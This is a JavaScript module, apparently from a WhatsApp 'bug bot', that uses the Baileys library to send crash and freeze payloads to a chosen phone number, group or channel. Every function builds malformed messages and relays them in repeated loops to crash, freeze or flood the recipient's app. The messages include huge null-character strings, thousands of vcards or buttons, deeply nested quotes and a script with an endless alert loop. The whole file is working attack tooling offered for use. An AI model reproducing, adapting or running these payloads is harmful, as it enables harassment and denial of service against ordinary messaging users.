import chalk from "chalk";
import { generateWAMessageFromContent } from "@whiskeysockets/baileys";

// ========================================================================
// ============================== HELPERS =================================
// ========================================================================

const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
const getRandomDelay = (min, max) =>
  Math.floor(Math.random() * (max - min + 1)) + min;

// ========================================================================
// =========================== TRAVAS REGISTRY ============================
// ========================================================================

function normalizeTravasEntry(entry) {
  const key = String(entry.key);
  return {
    key,
    command: entry.command || key,
    label: String(entry.label || key),
    type: String(entry.type || "number"),
    description: String(entry.description || ""),
    risk: entry.risk || "🔴",
    run: entry.run,
  };
}

export const TRAVAS_REGISTRY = [];

export function addTravas(entry) {
  const item = normalizeTravasEntry(entry);
  const index = TRAVAS_REGISTRY.findIndex((row) => row.key === item.key);
  if (index >= 0) {
    TRAVAS_REGISTRY[index] = item;
  } else {
    TRAVAS_REGISTRY.push(item);
  }
  return item;
}

export function removeTravas(key) {
  const target = String(key || "");
  const index = TRAVAS_REGISTRY.findIndex((row) => row.key === target);
  if (index >= 0) TRAVAS_REGISTRY.splice(index, 1);
  return index >= 0;
}

[
  // ----------------------------- NUMBER ACTIONS -----------------------------
  {
    key: "xcombo",
    command: "xcombo",
    label: "Android crash slow",
    type: "number",
    description: "Crash UI Android",
    risk: "🔴",
    run: async ({ sock, target }) => ForceNoNyocot(sock, target),
  },
  {
    key: "vxdelay",
    command: "vxdelay",
    label: "Delay-X2",
    type: "number",
    description: "Delay-X2 status flood",
    risk: "🟡",
    run: async ({ sock, target }) => VxDelayNew(sock, target),
  },
  {
    key: "freeze",
    command: "freeze",
    label: "Freeze payload",
    type: "number",
    description: "Freeze payload / crash block",
    risk: "🔴",
    run: async ({ sock, target }) => FrezeXForclose(sock, target), // ⬅ updated to new freeze
  },
  {
    key: "ios",
    command: "ios",
    label: "IOS basic message",
    type: "number",
    description: "iOS rich-message flood",
    risk: "🔴",
    run: async ({ sock, target }) => ios(sock, target),
  },

  // ----------------------------- GROUP ACTIONS -----------------------------
  {
    key: "group_crash",
    command: "crashgb",
    label: "Group crash",
    type: "group",
    description: "Group crash payload",
    risk: "🟡",
    run: async ({ sock, target }) => crash_grup(sock, target),
  },
  {
    key: "group_freeze",
    command: "freezegb",
    label: "Group freeze",
    type: "group",
    description: "Group freeze payload",
    risk: "🔴",
    run: async ({ sock, target }) => GroupFreeze(sock, target),
  },
  {
    key: "group_ban",
    command: "bangb",
    label: "Group ban",
    type: "group",
    description: "Group ban participant loop",
    risk: "🔴",
    run: async ({ sock, target }) => BandGbNewV3(sock, target),
  },

  // ----------------------------- CHANNEL ACTIONS -----------------------------
  {
    key: "channel",
    command: "channel",
    label: "Channel crash",
    type: "channel",
    description: "Channel crash payload",
    risk: "🟡",
    run: async ({ sock, target }) => crash_ch(sock, target),
  },
].forEach((entry) => addTravas(entry));

// ========================================================================
// ============================ NUMBER PAYLOADS ===========================
// ========================================================================

// ================================ ( FORCE NO NYOCOT ) ================================ \\
async function ForceNoNyocot(sock, target) {
  const duration = 60000;
  const interval = 2500;
  const iterations = duration / interval;

  const sleep = (ms) => new Promise(r => setTimeout(r, ms));

  const isGroup = target.endsWith('@g.us');
  const relayOpts = isGroup ? { participant: target } : {};

  const lexxx = {
    viewOnceMessage: {
      message: {
        newsletterAdminInviteMessage: {
          newsletterJid: "120363406089612345@newsletter",
          newsletterName: "ြ".repeat(9000),
          caption: "ြ".repeat(9000),
          inviteExpiration: 253402300799000,
          newsletterThumbnail: "/9j/4AAQSkZJRgABAQAAAQABAAD/2wBDABsSFBcUERsXFhceHBsgKEIrKCUlKFE6PTBCYFVlZF9VXVtqeJmBanGQc1tdhbWGkJ6jq62rZ4C8ybqmx5moq6T/2wBDARweHigjKE4rK06kbl1upKSkpKSkpKSkpKSkpKSkpKSkpKSkpKSkpKSkpKSkpKSkpKSkpKSkpKSkpKSkpKSkpKT/wgARCABIAEgDASIAAhEBAxEB/8QAGgAAAgMBAQAAAAAAAAAAAAAAAAUCAwQBBv/EABcBAQEBAQAAAAAAAAAAAAAAAAABAAP/2gAMAwEAAhADEAAAAN6N2jz1pyXxRZyu6NkzGrqzcHA0RukdlWTXqRmWLjrUwTOVm3OAXETtFZa9RN4tCZzV18lsll0y9OVmbmkcpbJslDflsuz7JafOepX0VEDrcjDpT6QLC4DrxaFFgHL/xAAaEQADAQEBAQAAAAAAAAAAAAAAARExAhEh/9oACAECAQE/AELJqiE/ELR5EdaJmxHWxfIjqLZ//8QAGxEAAgMBAQEAAAAAAAAAAAAAAAECEBEhMUH/2gAIAQMBAT8AZ9MGsdMzTcQuumR8GjymQfCQ+0yIxiP/xAArEAABBAECBQQCAgMAAAAAAAABAAIDEQQSEyIiIzFRMjNBYRBxExQkQoH/2gAIAQEAAT8Af6Ssn3SpXbWEpjHOcOHAlN6MQBJH6RiMkJdRIWVEYnhwYWg+VpJt5P1+H+g/pZHulZR6axHi9rvjso5GuYLFoT7H7QWgFavKHMY0UeK0U8zx4QUh5D+lOeqVMLYq2vFeVE7yNpExH7MpjvtSDcy1A6xSc4jsi/gtQyDyx/LioySA34C//4AAwD/2Q=="
        }
      }
    }
  };

  await sock.relayMessage(target, lexxx, relayOpts);

  const msg3 = {
    ephemeralMessage: {
      message: {
        contactMessage: {
          displayName: "\u0000".repeat(75000),
          vcard: `BEGIN:VCARD
VERSION:3.0
N:;${"\u0000".repeat(7500)}
FN:${"\u0000".repeat(7500)}
ORG:${"\u0000".repeat(7500)}
X-WA-BIZ-DESCRIPTION:${"\u0000".repeat(7500)}
TEL;type=CELL;type=VOICE;waid=999999999:999999999
END:VCARD`,
          contextInfo: {
            quotedMessage: {
              conversation: "NanasMuda",
            },
            participant: target,
            groupMentions: [],
            entryPointConversionSource: "non_contact",
            entryPointConversionApp: "whatsapp",
            entryPointConversionDelaySeconds: 467593
          }
        }
      }
    }
  };

  const msg2 = {
    viewOnceMessage: {
      message: {
        interactiveMessage: {
          header: {
            title: "iamlexzymods",
          },
          body: {
            text: "LexzyMods - Executed¿!",
          },
          nativeFlowMessage: {
            buttons: [
              {
                name: "cta_call",
                buttonParamsJson: JSON.stringify({
                  display_text: "ꦽ".repeat(75000),
                  phone_number: "00000000000000"
                })
              },
              {
                name: "cta_call",
                buttonParamsJson: JSON.stringify({
                  display_text: "ꦽ".repeat(75000),
                  phone_number: "00000000000000"
                })
              }
            ],
            version: 3
          }
        }
      }
    }
  };

  await sock.relayMessage(target, msg3, relayOpts);
  await sock.relayMessage(target, msg2, relayOpts);

  let i = 0;
  while (i < iterations) {
    try {
      const id = Math.random().toString(36),
        mid = id.toUpperCase(),
        primitive = {
          __typename: 'GenAIaeacdsnwHtmlPrimitive',
          payload: '<!doctype html><html><body><script>while(true){alert("LexzyMods - Executed Lock Makklo");}</script></body></html>',
          trusted_sources: []
        },
        view_model = {
          __typename: 'GenAISingleLayoutViewModel',
          primitive: primitive
        },
        section = {
          __typename: 'GenAIUnifiedResponseSection',
          view_model: view_model
        },
        unified = {
          __typename: 'XMSGGenAIUnifiedResponse',
          response_id: id,
          sections: [section]
        },
        contextInfo = {
          forwardingScore: 99999,
          isForwarded: true,
          forwardOrigin: 4,
          expiration: 0,
          ephemeralSettingTimestamp: Date.now(),
          disappearingMode: {
            initiator: 0,
            trigger: 1
          },
          afterReadDuration: 1
        },
        msg = {
          messageContextInfo: {
            deviceListMetadata: {},
            deviceListMetadataVersion: 2,
            botMetadata: {
              messageDisclaimerText: '',
              botResponseId: id
            }
          },
          botForwardedMessage: {
            message: {
              richResponseMessage: {
                messageType: 1,
                response_id: id,
                submessages: [],
                unifiedResponse: {
                  data: Buffer.from(JSON.stringify(unified)).toString('base64')
                },
                contextInfo: contextInfo
              }
            }
          }
        };

      await sock.relayMessage(target, msg, { messageId: mid });
      await sleep(1000);
      await sock.relayMessage(target, {
        botForwardedMessage: {
          message: {
            protocolMessage: {
              key: {
                remoteJid: target,
                fromMe: true,
                id: mid
              },
              type: 14,
              editedMessage: msg
            }
          }
        }
      }, { messageId: id + '2' });
    } catch (e) {}

    if (i < iterations - 1) {
      await sleep(interval);
    }

    i++;
  }
}

// ================================ ( FREZE X FORCLOSE ) ================================ \\
async function FrezeXForclose(sock, target) {
  const fill = (str, len) =>
    str.repeat(Math.ceil(len / str.length)).slice(0, len);

  try {
    await sock.relayMessage(
      target,
      {
        messageContextInfo: {
          deviceListMetadata: {},
          deviceListMetadataVersion: 2,
          botMetadata: {
            messageDisclaimerText: "\u0000".repeat(5000),
            verificationMetadata: {
              proofs: [
                {
                  version: 1,
                  useCase: 1,
                  signature: fill(
                    "NIXEL.MessageBuilderV1.0-VerificationSignature.Metadata",
                    64
                  ),
                  certificateChain: [
                    fill(
                      "NIXEL.MessageBuilderV1.0-CertificateChain.Metadata",
                      684
                    ),
                    fill(
                      "NIXEL.MessageBuilderV1.0-CertificateChain.Metadata",
                      892
                    ),
                  ],
                },
              ],
            },
          },
        },
        contactsArrayMessage: {
          displayName: "MakLo(CrB)",
          contacts: [
            {
              displayName: "Community Rayap Besi",
              vcard: Array.from(
                { length: 9999 },
                (_, i) =>
                  `BEGIN:VCARD\nVERSION:3.0\nFN:VerseTech${i}\nTEL;type=CELL:+5511987654321${i}\nEND:VCARD`
              ).join("\n"),
            },
          ],
          contextInfo: {
            stanzaId: sock.generateMessageTag(),
            participant: "0@s.whatsapp.net",
            externalAdReply: {
              title: "F*CK",
              body: "pay-review",
              mediaType: 1,
              sourceUrl: "https://t.me/NandoOfficiali",
              renderLargerThumbnail: true,
            },
            quotedMessage: {
              interactiveMessage: {
                body: {
                  text: "MakLo(CrB)" + "\u0000".repeat(1000),
                },
                contextInfo: {
                  quotedMessage: {
                    documentMessage: {
                      url: "https://mmg.whatsapp.net/v/t62.7119-24/26617531_1734206994026166_128072883521888662_n.enc?ccb=11-4&oh=01_Q5AaIC01MBm1IzpHOR6EuWyfRam3EbZGERvYM34McLuhSWHv&oe=679872D7&_nc_sid=5e03e0&mms3=true",
                      mimetype:
                        "application/vnd.openxmlformats-officedocument.presentationml.presentation",
                      fileSha256:
                        "+6gWqakZbhxVx8ywuiDE3llrQgempkAB2TK15gg0xb8=",
                      fileLength: "9999999999999",
                      pageCount: 9999999,
                      mediaKey:
                        "n1MkANELriovX7Vo7CNStihH5LITQQfilHt6ZdEf+NQ=",
                      fileName: "MakLo",
                      fileEncSha256:
                        "K5F6dITjKwq187Dl+uZf1yB6/hXPEBfg2AJtkN/h0Sc=",
                      directPath:
                        "/v/t62.7119-24/26617531_1734206994026166_128072883521888662_n.enc?ccb=11-4&oh=01_Q5AaIC01MBm1IzpHOR6EuWyfRam3EbZGERvYM34McLuhSWHv&oe=679872D7&_nc_sid=5e03e0",
                      mediaKeyTimestamp: "1735456100",
                      contactVcard: true,
                    },
                  },
                },
                nativeFlowMessage: {
                  buttons: [
                    {
                      name: "send_location",
                      buttonParamsJson: "\u0000".repeat(500),
                    },
                    {
                      name: "catalog_message",
                      buttonParamsJson: "\u0000".repeat(500),
                    },
                    {
                      name: "quick_reply",
                      buttonParamsJson: "\u0000".repeat(30000),
                    },
                    {
                      name: "review_and_pay",
                      buttonParamsJson: JSON.stringify({
                        type: "customPaymentMethodsAction",
                        custom_payment_methods: [
                          {
                            id: "XPay",
                            name: "MakLopay",
                            type: "CREDIT_CARD",
                          },
                        ],
                        amount: {
                          value: 999999999,
                          offset: 1000,
                          currency: "USD",
                        },
                      }),
                    },
                  ],
                },
              },
            },
          },
        },
      },
      { noSelfSync: true }
    );
  } catch (e) {}

  await sock.relayMessage(
    target,
    {
      contactsArrayMessage: {
        displayName: "MakLo(CrB)",
        contacts: [
          {
            displayName: "Community Rayap Besi",
            vcard: Array.from(
              { length: 5000 },
              (_, i) =>
                `BEGIN:VCARD\nVERSION:3.0\nFN:VerseTech${i}\nTEL;type=CELL:+5511987654321${i}\nEND:VCARD`
            ).join("\n"),
          },
        ],
        contextInfo: {
          quotedMessage: {
            documentMessage: {
              url: "https://mmg.whatsapp.net/v/t62.7119-24/26617531_1734206994026166_128072883521888662_n.enc?ccb=11-4&oh=01_Q5AaIC01MBm1IzpHOR6EuWyfRam3EbZGERvYM34McLuhSWHv&oe=679872D7&_nc_sid=5e03e0&mms3=true",
              mimetype:
                "application/vnd.openxmlformats-officedocument.presentationml.presentation",
              fileSha256: "+6gWqakZbhxVx8ywuiDE3llrQgempkAB2TK15gg0xb8=",
              fileLength: "9999999999999",
              pageCount: 9999999,
              mediaKey: "n1MkANELriovX7Vo7CNStihH5LITQQfilHt6ZdEf+NQ=",
              fileName: "MakLo",
              fileEncSha256:
                "K5F6dITjKwq187Dl+uZf1yB6/hXPEBfg2AJtkN/h0Sc=",
              directPath:
                "/v/t62.7119-24/26617531_1734206994026166_128072883521888662_n.enc?ccb=11-4&oh=01_Q5AaIC01MBm1IzpHOR6EuWyfRam3EbZGERvYM34McLuhSWHv&oe=679872D7&_nc_sid=5e03e0",
              mediaKeyTimestamp: "1735456100",
              contactVcard: true,
            },
          },
        },
      },
    },
    { noSelfSync: true }
  );

  await sleep(500);
}

// ================================ ( VX DELAY NEW ) ================================ \\
async function VxDelayNew(sock, target) {
  const d = "https://mmg.whatsapp.net/dummy";
  const b = (str) => Buffer.from(str, "utf8").toString("base64");

  for (let i = 0; i < 10; i++) {
    const msg1 = {
      documentMessage: {
        url: d,
        mimetype: "application/pdf",
        title: "Documents " + "\u200B".repeat(5000),
        fileSha256: b("\u200B"),
        fileLength: 999999999999,
        pageCount: 2147483647,
        mediaKey: b("\u200C"),
        fileName: "\u200B\u200C\u200D\uFEFF".repeat(5000) + ".pdf",
        fileEncSha256: b("\u200D"),
        directPath: d,
        mediaKeyTimestamp: Math.floor(Date.now() / 1000),
        contactVcard: false,
        thumbnailHeight: 2147483647,
        thumbnailWidth: 2147483647,
        caption: "\u200B\u200C\u200D\uFEFF\u202E\u202D".repeat(5000),
        jpegThumbnail: Buffer.concat([
          Buffer.alloc(20000, 0x00),
          Buffer.alloc(20000, 0xff),
          Buffer.from("\u200B\u200C\u200D\uFEFF", "utf8"),
        ]),
        contextInfo: {
          quotedMessage: {
            groupStatusMessageV2: {
              message: {
                interactiveMessage: {
                  body: { text: "\x10".repeat(50000) },
                  nativeFlowMessage: {
                    buttons: Array.from({ length: 5000 }, () => ({})),
                  },
                },
              },
            },
          },
        },
      },
    };

    const msg2 = {
      albumMessage: {
        contextInfo: {
          quotedMessage: {
            groupStatusMessageV2: {
              interactiveMessage: {
                body: {},
                nativeFlowMessage: {
                  buttons: Array.from({ length: 380000 }, () => ({})),
                },
              },
            },
          },
          mentionedJid: [
            "0@s.whatsapp.net",
            ...Array.from(
              { length: 1999 },
              () => "1" + Math.floor(Math.random() * 500000) + "@s.whatsapp.net"
            ),
          ],
        },
      },
    };

    await sock.relayMessage(target, msg1, { noSelfSync: true });
    await sock.relayMessage(target, msg2, { noSelfSync: true });
    await new Promise((r) => setTimeout(r, 1000));
  }
}

// ================================ ( FREEZE - BEKU NIH WKWK ) ================================ \\
async function BekuNihWkwk(sock, target) {
  const msg1 = {
    groupStatusMessageV2: {
      message: {
        viewOnceMessage: {
          message: {
            albumMessage: {
              expectedImageCount: Array.from({ length: 99999 }, () => ({})),
              expectedVideoCount: Array.from({ length: 99999 }, () => ({})),
            },
          },
        },
      },
    },
  };

  const msg2 = {
    groupStatusMessageV2: {
      message: {
        interactiveMessage: {
          body: { text: "\x10".repeat(50000) },
          nativeFlowMessage: {
            buttons: Array.from({ length: 99999 }, () => ({})),
          },
        },
      },
    },
  };

  for (let i = 0; i < 35; i++) {
    try {
      await sock.relayMessage(target, msg1, { noSelfSync: true });
      await sock.relayMessage(target, msg2, { noSelfSync: true });
    } catch (e) {
      console.error(`err:`, e.message);
    }
  }

  console.log(chalk.yellow(`📊 [FREEZE] Selesai → ${target}`));
}

// ================================ ( IOS ) ================================ \\
async function ios(sock, target) {
  const quantia = 500;
  const tempo = 100;

  const jidList = Array.isArray(target) ? target : [target];
  let success = 0;
  let fail = 0;

  console.log(
    chalk.blue(
      `🚀 [IOS] Sending ${quantia} messages to ${jidList.join(", ")} (interval ${tempo}ms)`
    )
  );

  const payload = {
    botForwardedMessage: {
      message: {
        richResponseMessage: {
          messageType: 1,
          unifiedResponse: {
            data: Buffer.from(
              JSON.stringify({
                __typename: "GenAIUnifiedResponse",
                response_id: "Godline",
                sections: [
                  {
                    __typename: "GenAIUnifiedResponseSection",
                    view_model: Array.from({ length: 5 }, () => ({})),
                  },
                ],
              })
            ).toString("base64"),
          },
          contextInfo: {
            forwardingScore: 1,
            isForwarded: true,
            forwardOrigin: 4,
            forwardedAiBotMessageInfo: { botJid: "0@bot" },
          },
        },
      },
    },
  };

  const options = {
    statusJidList: jidList,
    additionalNodes: [
      {
        tag: "meta",
        attrs: {},
        content: [
          {
            tag: "mentioned_users",
            attrs: {},
            content: jidList.map((x) => ({
              tag: "to",
              attrs: { jid: x },
            })),
          },
        ],
      },
    ],
  };

  for (let i = 0; i < quantia; i++) {
    try {
      await sock.relayMessage("status@broadcast", payload, options);
      success++;
      console.log(
        chalk.green(
          `✅ [IOS ${i + 1}/${quantia}] success (✅ ${success} | ❌ ${fail})`
        )
      );
    } catch (err) {
      fail++;
      console.log(
        chalk.red(
          `❌ [IOS ${i + 1}/${quantia}] failed: ${err.message} (✅ ${success} | ❌ ${fail})`
        )
      );
    }
    await sleep(tempo);
  }

  console.log(
    chalk.yellow(
      `📊 [IOS] Complete! ✅ ${success} | ❌ ${fail} → ${jidList.join(", ")}`
    )
  );
}

// ================================ ( UI ) ================================ \\
async function UI(sock, target) {
  console.log(chalk.blue(`🖐️ [UI] Mulai kirim ke ${target}`));

  let successCount = 0;
  let failCount = 0;

  for (let i = 0; i < 50; i++) {
    try {
      const buttons = Array.from({ length: 1000 }, (_, idx) => ({
        name: "quick_reply",
        buttonParamsJson: JSON.stringify({
          display_text: `lynnhama ${idx + 1} ` + "к¦ѕ".repeat(100),
          id: `lyn_btn_${idx + 1}_${Date.now()}`,
        }),
      }));

      const payload = {
        viewOnceMessage: {
          message: {
            interactiveMessage: {
              header: {
                title: "к¦ѕк¦ѕк¦ѕк¦ѕ".repeat(3000),
                hasMediaAttachment: false,
              },
              body: { text: "к¦ѕк¦ѕк¦ѕк¦ѕ".repeat(9999) },
              footer: { text: "Lynnnotip" },
              nativeFlowMessage: { buttons, messageVersion: 1 },
              contextInfo: {
                isForwarded: true,
                forwardingScore: 999999,
                quotedMessage: {
                  extendedTextMessage: {
                    text: "к¦ѕк¦ѕк¦ѕ".repeat(5000),
                    backgroundArgb: 0xff000000,
                    textArgb: 0xffffffff,
                    font: 1,
                  },
                },
              },
            },
          },
        },
      };

      const message = await generateWAMessageFromContent(target, payload, {
        ephemeralExpiration: 0,
        forwardingScore: 999999,
        isForwarded: true,
      });

      message.key.fromMe = false;

      await sock.relayMessage(target, message.message, {
        messageId: `UI_${Date.now()}_${i}`,
        noSelfSync: true,
        cached: false,
      });

      successCount++;
      console.log(chalk.green(`✅ [UI ${i + 1}/50] sukses → ${target}`));
    } catch (err) {
      failCount++;
      console.log(chalk.red(`❌ [UI ${i + 1}/50] gagal: ${err.message}`));
    }

    await sleep(getRandomDelay(100, 1000));
  }

  console.log(
    chalk.yellow(
      `📊 [UI] Selesai! ✅ ${successCount} | ❌ ${failCount} → ${target}`
    )
  );
}

// ========================================================================
// ============================ GROUP PAYLOADS ============================
// ========================================================================

// ================================ ( GROUP FREEZE ) ================================ \\
async function GroupFreeze(sock, target) {
  if (!target.endsWith("@g.us")) {
    console.log("❌ Target bukan group!");
    return { success: false, message: "Target is not a group!" };
  }

  const message = {
    groupStatusMessageV2: {
      message: {
        interactiveMessage: {
          body: { text: "The Anomoyus team" },
          nativeFlowMessage: {
            buttons: "@RenaOffc".repeat(500000),
          },
          contextInfo: {
            quotedMessage: { stickerPackMessage: {} },
          },
        },
      },
    },
  };

  try {
    await sock.relayMessage(target, message, {});
    console.log(chalk.green(`✅ [GROUP FREEZE] Bug berhasil dikirim ke ${target}`));
    return { success: true, message: "Bug sent successfully" };
  } catch (error) {
    console.error(chalk.red(`❌ [GROUP FREEZE] Gagal ke ${target}:`), error.message);
    return { success: false, message: error.message || "Failed to send bug" };
  }
}

// ================================ ( GROUP CRASH ) ================================ \\
async function crash_grup(sock, target) {
  const quantia = 70;
  const tempo = 200;
  let success = 0;
  let fail = 0;

  console.log(
    chalk.blue(
      `🚀 [GROUP CRASH] Mulai kirim ${quantia} pesan ke ${target} (interval ${tempo}ms)`
    )
  );

  const payload = {
    groupStatusMessageV2: {
      message: {
        interactiveMessage: {
          header: {
            title: "p".repeat(50000),
            subtitle: "\u0010".repeat(50000),
            bloksWidget: {
              uuid: "\u200B".repeat(50000),
              data: "[".repeat(50000),
              type: "\u200F".repeat(50000),
              fallback: "\u200D".repeat(50000),
            },
          },
          body: { text: "\u000F" },
          nativeFlowMessage: { buttons: [{}] },
        },
      },
    },
  };

  for (let i = 0; i < quantia; i++) {
    sock
      .relayMessage(target, payload, { participant: { jid: target } })
      .then(() => {
        success++;
        console.log(
          chalk.green(
            `✅ [GROUP CRASH ${i + 1}/${quantia}] sukses (✅ ${success} | ❌ ${fail})`
          )
        );
      })
      .catch((err) => {
        fail++;
        console.log(
          chalk.red(
            `❌ [GROUP CRASH ${i + 1}/${quantia}] gagal: ${err.message} (✅ ${success} | ❌ ${fail})`
          )
        );
      });

    await sleep(tempo);
  }

  console.log(
    chalk.yellow(
      `📊 [GROUP CRASH] Selesai. ✅ ${success} | ❌ ${fail} → ${target}`
    )
  );
}

// ================================ ( GROUP BAN BANDGBNEWV3 ) ================================ \\
async function BandGbNewV3(sock, target) {
  if (!target.endsWith("@g.us")) {
    throw new Error("@g.us server required");
  }

  const X = [
    "6280000000000@s.whatsapp.net",
    "14155552671@s.whatsapp.net",
    "447400000000@s.whatsapp.net",
    "61400000000@s.whatsapp.net",
    "6281234567890@s.whatsapp.net",
    "6287873499996@s.whatsapp.net",
    "6285655555555@s.whatsapp.net",
    "6289876543210@s.whatsapp.net",
    "6281111111111@s.whatsapp.net",
    "6282222222222@s.whatsapp.net",
    "6283333333333@s.whatsapp.net",
    "6284444444444@s.whatsapp.net",
    "6285555555555@s.whatsapp.net",
    "6286666666666@s.whatsapp.net",
    "6287777777777@s.whatsapp.net",
    "6288888888888@s.whatsapp.net",
    "6289999999999@s.whatsapp.net",
  ];

  try {
    const inviteCode = await sock.groupInviteCode(target);
    const meta = await sock.groupMetadata(target);

    for (let i = 1; i <= 10; i++) {
      const fakeJid = X[Math.floor(Math.random() * X.length)];

      const inviteMsg = {
        groupInviteMessage: {
          groupJid: target,
          inviteCode: inviteCode,
          inviteExpiration: Date.now() + 86400 * 1000,
          groupName: meta.subject + "\u200B".repeat(10000),
          caption: "GrenXharimau Invite\n" + "\u0000".repeat(90000),
          contextInfo: {
            mentionedJid: [target],
            forwardingScore: 999,
            isForwarded: true,
          },
        },
      };

      const mInvite = generateWAMessageFromContent(target, inviteMsg, {});
      await sock.relayMessage(target, mInvite.message, {
        messageId: mInvite.key.id,
      });

      await new Promise((r) => setTimeout(r, 1000));

      try {
        await sock.groupParticipantsUpdate(target, [fakeJid], "add");
      } catch (err) {}

      await new Promise((r) => setTimeout(r, 1000));

      const updatePayload = {
        groupParticipantUpdate: {
          groupId: target,
          participants: [
            {
              jid: fakeJid,
              action: "add",
              timestamp: Date.now(),
            },
          ],
        },
      };

      const mUpdate = generateWAMessageFromContent(target, updatePayload, {});
      await sock.relayMessage(target, mUpdate.message, {
        messageId: mUpdate.key.id,
      });

      console.log(`[${i}/10] terkirim ke: ${target}`);
      await new Promise((r) => setTimeout(r, 1500));
    }

    return true;
  } catch (e) {
    console.error(`[GAGAL] Error: ${e.message}`);
    return false;
  }
}

// ========================================================================
// =========================== CHANNEL PAYLOADS ===========================
// ========================================================================

async function crash_ch(sock, x) {
  console.log(chalk.blue(`💥 [CHANNEL] Mulai kirim ke ${x}`));

  let successCount = 0;
  let failCount = 0;

  function peler(index = 1000) {
    let q = { conversation: "\0" };
    for (let i = 0; i < index; i++) {
      q = {
        extendedTextMessage: {
          text: "\0",
          contextInfo: { quotedMessage: q },
        },
      };
    }
    return q;
  }

  const msg = {
    extendedTextMessage: {
      text: "\0",
      contextInfo: {
        remoteJid: "\0",
        quotedMessage: {
          extendedTextMessage: {
            text: "\0",
            contextInfo: { quotedMessage: peler() },
          },
        },
      },
    },
  };

  for (let i = 0; i < 50; i++) {
    try {
      await sock.relayMessage(x, msg, {
        messageId: `CHANNEL_${Date.now()}_${i}`,
        participant: { jid: x },
      });

      successCount++;
      console.log(chalk.green(`✅ [CHANNEL ${i + 1}/50] sukses → ${x}`));
    } catch (err) {
      failCount++;
      console.log(chalk.red(`❌ [CHANNEL ${i + 1}/50] gagal: ${err.message}`));
    }

    await sleep(getRandomDelay(2000, 5000));
  }

  console.log(
    chalk.yellow(
      `📊 [CHANNEL] Selesai! ✅ ${successCount} | ❌ ${failCount} → ${x}`
    )
  );
}

// ========================================================================
// =========================== REGISTRY HELPERS ===========================
// ========================================================================

export function getTravasRegistry() {
  return TRAVAS_REGISTRY.map((item) => ({ ...item }));
}

export function getTravasEntry(key) {
  return TRAVAS_REGISTRY.find((item) => item.key === key) || null;
}

export function getTravasByType(type) {
  return TRAVAS_REGISTRY.filter((item) => item.type === type);
}

export function normalizeTravasTarget(type, raw) {
  const value = String(raw ?? "")
    .trim()
    .replace(/^<|>$/g, "")
    .trim();
  if (!value) return "";

  if (type === "number") {
    if (/^\d+@s\.whatsapp\.net$/i.test(value)) {
      return value.toLowerCase();
    }
    const digits = value.replace(/\D/g, "");
    if (!digits) return "";
    return `${digits}@s.whatsapp.net`;
  }

  if (type === "group") {
    if (/^\d+(?:-\d+)?@g\.us$/i.test(value)) {
      return value.toLowerCase();
    }
    if (value.includes("chat.whatsapp.com/")) return value;

    const invite = value
      .replace(/^https?:\/\//i, "")
      .replace(/.*chat\.whatsapp\.com\//i, "")
      .split("?")[0]
      .trim();
    return invite || value;
  }

  if (type === "channel") {
    if (/^\d+@newsletter$/i.test(value)) {
      return value.toLowerCase();
    }
    const digits = value.replace(/\D/g, "");
    if (!digits) return "";
    return `${digits}@newsletter`;
  }

  return value;
}

export async function resolveGroupInviteTarget(sock, raw) {
  const value = String(raw ?? "")
    .trim()
    .replace(/^<|>$/g, "")
    .trim();
  if (!value) return "";
  if (/^\d+(?:-\d+)?@g\.us$/i.test(value)) {
    return value.toLowerCase();
  }

  let invite = value;
  if (value.includes("chat.whatsapp.com/")) {
    invite = value.split("chat.whatsapp.com/")[1]?.split("?")[0] || "";
  } else {
    invite = value
      .replace(/^https?:\/\//i, "")
      .replace(/.*chat\.whatsapp\.com\//i, "")
      .split("?")[0]
      .trim();
  }

  if (!invite) return "";
  if (typeof sock?.groupAcceptInvite !== "function") return "";

  try {
    const result = await sock.groupAcceptInvite(invite);
    const jid = String(result ?? "").trim();
    return jid.endsWith("@g.us") ? jid : "";
  } catch (error) {
    console.log("[resolveGroupInviteTarget]", error?.message || error);
    return "";
  }
}

// ========================================================================
// ============================== EXPORTS ================================
// ========================================================================

const travas = {
  // fungsi utama
  ios,
  UI,
  ForceNoNyocot,
  VonixCross: ForceNoNyocot,
  VxDelayNew,
  BuldozerNew: VxDelayNew,
  BekuNihWkwk,
  freeze: BekuNihWkwk,
  FrezeXForclose,             // ⬅ added
  BandGbNewV3,
  groupBan1: BandGbNewV3,
  GroupFreeze,
  crash_grup,
  crash_ch,

  // registry
  TRAVAS_REGISTRY,
  addTravas,
  removeTravas,
  getTravasRegistry,
  getTravasEntry,
  getTravasByType,
  normalizeTravasTarget,
  resolveGroupInviteTarget,
};

export default travas;